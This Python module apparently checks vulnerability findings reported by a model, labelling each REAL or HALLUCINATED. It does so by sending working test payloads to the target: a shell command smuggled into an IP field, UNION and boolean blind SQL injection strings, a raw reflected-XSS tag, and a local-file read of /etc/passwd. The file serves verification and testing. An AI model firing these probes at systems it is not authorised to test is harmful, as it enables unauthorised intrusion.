import re
import secrets

from tools.tools import _session


def _clean_param(parameter: str) -> str:
    """Keep only the raw parameter name: 'ip (POST)' -> 'ip', 'id (GET)' -> 'id'."""
    if not parameter:
        return parameter
    return re.split(r"[\s(]", parameter.strip())[0]


def verify_command_injection(finding: dict, extra_fields: dict = None) -> dict:
    """Independently re-test a claimed command injection using a COMPUTED proof."""
    url = finding["url"]
    parameter = _clean_param(finding["parameter"])

    a = secrets.randbelow(90000) + 10000
    b = secrets.randbelow(90000) + 10000
    expected = str(a * b)

    payload = f"127.0.0.1; echo PROOF=$(({a}*{b}))"
    data = {parameter: payload}
    if extra_fields:
        data.update(extra_fields)

    try:
        resp = _session.post(url, data=data, timeout=30)
    except Exception as e:
        return {"verified": False, "expected": expected, "error": str(e)}

    return {"verified": expected in resp.text, "expected": expected, "payload": payload, "status": resp.status_code}


def verify_sqli(finding: dict, extra_fields: dict = None) -> dict:
    """Independently re-test a claimed SQL injection using a COMPUTED proof (UNION product)."""
    url = finding["url"]
    parameter = _clean_param(finding["parameter"])

    a = secrets.randbelow(90000) + 10000
    b = secrets.randbelow(90000) + 10000
    expected = str(a * b)

    payload = f"1' UNION SELECT {a}*{b},NULL-- -"
    params = {parameter: payload}
    if extra_fields:
        params.update(extra_fields)

    try:
        resp = _session.get(url, params=params, timeout=30)
    except Exception as e:
        return {"verified": False, "expected": expected, "error": str(e)}

    return {"verified": expected in resp.text, "expected": expected, "payload": payload, "status": resp.status_code}


def verify_blind_sqli(finding: dict, extra_fields: dict = None) -> dict:
    """Confirm boolean-based blind SQLi: a TRUE condition behaves like the baseline,
    a FALSE one behaves differently. Random numbers rule out coincidence."""
    url = finding["url"]
    parameter = _clean_param(finding["parameter"])
    n = secrets.randbelow(90000) + 10000
    m = n + 1  # guaranteed different

    def q(value):
        params = {parameter: value}
        if extra_fields:
            params.update(extra_fields)
        try:
            return _session.get(url, params=params, timeout=30)
        except Exception:
            return None

    base = q("1")                          # valid id -> positive response
    t = q(f"1' AND '{n}'='{n}")            # always TRUE
    f = q(f"1' AND '{n}'='{m}")            # always FALSE

    if base is None or t is None or f is None:
        return {"verified": False, "error": "request failed"}

    verified = (t.status_code == base.status_code) and (f.status_code != base.status_code)
    return {"verified": verified, "expected": "true-condition matches baseline, false-condition differs"}


def verify_xss_reflected(finding: dict, extra_fields: dict = None) -> dict:
    """Confirm reflected XSS at the HTTP level: a unique tag comes back UNENCODED.
    Note: proves unsanitized HTML reflection, not browser execution."""
    url = finding["url"]
    parameter = _clean_param(finding["parameter"])
    marker = f"<xss{secrets.token_hex(4)}>"   # unique raw tag

    params = {parameter: marker}
    if extra_fields:
        params.update(extra_fields)

    try:
        resp = _session.get(url, params=params, timeout=30)
    except Exception as e:
        return {"verified": False, "expected": marker, "error": str(e)}

    return {"verified": marker in resp.text, "expected": marker}


def verify_lfi(finding: dict, extra_fields: dict = None) -> dict:
    """Confirm local file read: request /etc/passwd and look for 'root:x:0:0:',
    a string that is NOT in the payload and only appears if the file was read."""
    url = finding["url"]
    parameter = _clean_param(finding["parameter"])
    marker = "root:x:0:0:"

    params = {parameter: "/etc/passwd"}
    if extra_fields:
        params.update(extra_fields)

    try:
        resp = _session.get(url, params=params, timeout=30)
    except Exception as e:
        return {"verified": False, "expected": marker, "error": str(e)}

    return {"verified": marker in resp.text, "expected": marker}


def verify_shell(run) -> dict:
    """Confirm a live shell truly executes commands, via a computed proof."""
    a = secrets.randbelow(90000) + 10000
    b = secrets.randbelow(90000) + 10000
    expected = str(a * b)
    out = run(f"echo PROOF=$(({a}*{b}))")
    return {"verified": expected in out, "expected": expected}


# Registry: maps a vulnerability type to its verifier. Grows per new class.
VERIFIERS = {
    "command_injection": verify_command_injection,
    "sqli": verify_sqli,
    "sqli_blind": verify_blind_sqli,
    "xss_reflected": verify_xss_reflected,
    "file_inclusion": verify_lfi,
}

# Normalize the various labels a model might use into our canonical keys.
ALIASES = {
    "os_command_injection": "command_injection",
    "command-injection": "command_injection",
    "cmdi": "command_injection",
    "rce": "command_injection",
    "sql_injection": "sqli",
    "sql-injection": "sqli",
    "sqlinjection": "sqli",
    "blind_sqli": "sqli_blind",
    "blind_sql_injection": "sqli_blind",
    "sql_injection_blind": "sqli_blind",
    "boolean_blind_sqli": "sqli_blind",
    "reflected_xss": "xss_reflected",
    "xss": "xss_reflected",
    "xss_r": "xss_reflected",
    "lfi": "file_inclusion",
    "local_file_inclusion": "file_inclusion",
    "path_traversal": "file_inclusion",
}


def _canonical(vuln_type: str) -> str:
    key = (vuln_type or "").strip().lower().replace(" ", "_")
    return ALIASES.get(key, key)


def classify_finding(finding: dict, extra_fields: dict = None) -> dict:
    """Classify one reported finding as REAL / HALLUCINATED / UNVERIFIED."""
    vuln_type = _canonical(finding.get("vuln_type"))
    verifier = VERIFIERS.get(vuln_type)
    if verifier is None:
        return {"label": "UNVERIFIED", "reason": f"no oracle for '{finding.get('vuln_type')}'"}

    verdict = verifier(finding, extra_fields=extra_fields)
    if verdict.get("error"):
        return {"label": "ERROR", **verdict}

    verdict["label"] = "REAL" if verdict["verified"] else "HALLUCINATED"
    return verdict